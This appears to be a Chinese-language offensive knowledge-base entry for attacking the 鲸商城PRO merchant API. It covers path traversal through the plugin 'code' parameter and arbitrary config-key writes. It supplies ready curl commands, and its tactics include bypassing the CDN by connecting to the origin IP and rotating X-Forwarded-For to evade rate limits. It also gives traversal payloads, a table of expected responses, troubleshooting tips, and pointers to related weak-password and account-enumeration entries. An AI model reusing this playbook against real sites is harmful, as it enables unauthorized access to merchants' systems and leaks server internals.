# 鲸商城PRO /merchantApi/Plugin/paramsUpdate —— code 未过滤拼路径 + 配置任意键写入

> 归类：path-traversal（路径拼接型）
> 危害定级：low。收到的是绝对路径/open_basedir 泄露 + 认证态配置写原语，未闭合到 RCE。
> 关联条目：本产品其他商户端面见 kb 801（商户弱口令拿 token）、600（XFF 解限流）、611（user/forget 账号枚举）、817（DataCleaning 插件 merchant 命名空间负面结论）、612（插件 Admin/Api 只读动作免登录）。

## 0. 前置条件

1. 目标为鲸商城PRO / 同构 ThinkPHP8 多租户商城，商户端 `/merchantApi/` 可达。
2. 持**任一有效商户 Merchant-Token**（普通商户即可，不需要管理员）。
   - 取得方式：`/merchantApi/user/login`（弱口令 + 逐发随机 X-Forwarded-For/True-Client-IP 解限流，见 kb 801/600；账号枚举见 kb 611）。
   - Token 放在请求头 **`Merchant-Token`**（不是 `Authorization: Bearer`，也不走 Cookie）。
3. 目标在 Cloudflare/CDN 之后时**必须直连源站**，并补上站点主域的转发头：

```bash
BASE=https://<HOST>
ORIGIN=<ORIGIN_IP>
TOKEN=<MERCHANT_TOKEN>
C="curl -s -k --noproxy '*' --resolve <HOST>:443:$ORIGIN \
   -H 'X-Forwarded-Host: <站点主域>' \
   -H "X-Forwarded-For: $RANDOM.$RANDOM.$RANDOM.$RANDOM" \
   -H 'Content-Type: application/json'"
```

> 节奏：单线程、≥3.8s/发、逐发随机 X-Forwarded-For。并发或固定 XFF 会被限流/挑战。

## 1. 拿会话（正控）

```bash
$C -X POST "$BASE/index.php/merchantApi/Plugin/user/login" \
   -d '{"username":"<MERCHANT_USER>","password":"<REDACTED>","safecode":"<REDACTED>"}'
# 200 / ~114B
# {"code":1,"msg":"success","data":{"token":"<uuid>"}}
```

## 2. 写原语成立（write → readback → rollback）

**改前先读基线**：

```bash
$C -H "Merchant-Token: $TOKEN" -X POST "$BASE/index.php/merchantApi/Plugin/detail" \
   -d '{"code":"DataCleaning"}'
# 200 / ~493B，记下 params.last_scan_time 原值（实测 1794624331）
```

**写入**：

```bash
$C -H "Merchant-Token: $TOKEN" -X POST "$BASE/index.php/merchantApi/Plugin/paramsUpdate" \
   -d '{"code":"DataCleaning","params":{"last_scan_time":1794700001}}'
# 200 / ~56B  {"code":1,"msg":"success","time":...,"data":null}
```

**回读确认持久化**：

```bash
$C -H "Merchant-Token: $TOKEN" -X POST "$BASE/index.php/merchantApi/Plugin/detail" \
   -d '{"code":"DataCleaning"}'
# params.last_scan_time == 1794700001
```

**回滚**同样的 paramsUpdate 写回原值，再 detail 复读确认。

## 3. 路径穿越 / 绝对路径泄露（本条核心）

```bash
$C -H "Merchant-Token: $TOKEN" -X POST "$BASE/index.php/merchantApi/Plugin/paramsUpdate" \
   -d '{"code":"../../../","params":{"CANARY<rand>":"MARK<rand>"}}'
```

```http
HTTP 500, 213B
{"code":2,"message":"is_file(): open_basedir restriction in effect. File(/www/wwwroot/<project>/plugin/../../../merchant_config.php) is not within the allowed path(s): (/www/wwwroot/<project>/:/tmp/)"}
```

三个结论一次拿到：
- `code` **原文**被拼进 `<项目根>/plugin/<code>/merchant_config.php`，无 basename / 无白名单 / 无 realpath 归一化；
- 泄露服务器绝对源码路径与插件目录结构；
- 泄露 `open_basedir` 允许路径（本项目根 + /tmp/），即后续任意写入类的落点范围。

## 4. 任意键写入（不受插件 form_fields 约束）

```bash
$C -H "Merchant-Token: $TOKEN" -X POST "$BASE/index.php/merchantApi/Plugin/paramsUpdate" \
   -d '{"code":"SyncGoodsPrice","params":{"CANARY<rand>":"MARK<rand>"}}'
# 200 success
$C -H "Merchant-Token: $TOKEN" -X POST "$BASE/index.php/merchantApi/Plugin/detail" \
   -d '{"code":"SyncGoodsPrice"}'
# params 里能读到该任意键
```

→ 接口对 params 不做 schema 校验，插件的 form_fields 只是前端约定。若某插件把配置项直接当路径/命令/模板参数用，可从这里注入；单看本接口本身写的是 PHP 数组配置文件，不直接构成执行。

## 5. 判据表（对照载荷，用来区分「被拦」和「被存在性判否」）

| code 取值 | 结果 | 含义 |
|---|---|---|
| `../../../` | 500 / 213B + `open_basedir restriction in effect` + 绝对路径 | **成立**：原文进路径拼接 |
| `zzNotExist999` | 200 / 103B `{"code":0,"msg":"没有找到插件，请确认插件是否已安装！"}` | 未过白名单，只被路径存在性检查判否 |
| `../application/extra/safecode` | 同上 200 / 103B | 同上（说明不是「禁止出现 ..」的黑名单，而是 is_file 判否） |
| `CardCleaner.php` | 同上 200 / 103B | 只认目录名，加后缀即失败 |

> 关键推理：如果 code 被字符白名单拦，返回值应与正常不存在插件一致但不该出现带 `..` 的绝对路径；出现 500 且路径里保留 `../../../` 原文，才证明是拼接而非归一化。

## 6. 未闭合的原因（别重复踩）

1. 目标文件名**写死** `merchant_config.php`，code 只能控制目录，不能控制文件名/后缀 → 无法直写 `.php` 马到可控名。
2. `<项目根>/plugin/` 在 ThinkPHP `public/` 文档根之外（该目录直读 404），写进去的 PHP 无法经 HTTP 直接访问。
3. 若穿越指向含 `merchant_config.php` 的目录，is_file 通过后会**覆盖**该插件的 merchant 配置（带破坏性），非必要不要拿线上插件目录试写。

## 7. 常见失败原因

- **没带 `X-Forwarded-Host`**：直连源站后落到默认站点/虚拟主机 → 404 或 103B 异常文案，误判为"接口不存在"。
- **走了本机系统代理**：拿到代理页/CF Managed Challenge，造出假 200。必须 `--noproxy '*'`（python 用 `trust_env=False`）。
- **Token 位置错**：放 `Authorization: Bearer` 或 Cookie → 401 `{"code":401,"msg":"请先登录！"}`。
- **请求太快/固定 XFF**：触发限流或 CF 1015，表现为空响应或挑战页。
- **500 但无 open_basedir 字样**：通常是穿越层级不够/路径不存在，is_file 在更早的分支就判否，换深度或换已知插件目录对照。

## 8. 复现证据（原始产物）

2026-11-14 执行机产物目录：`/opt/artex/data/tasks/6/i56183/`（detail_baseline.json、matrix1.json、plugin_list.json）。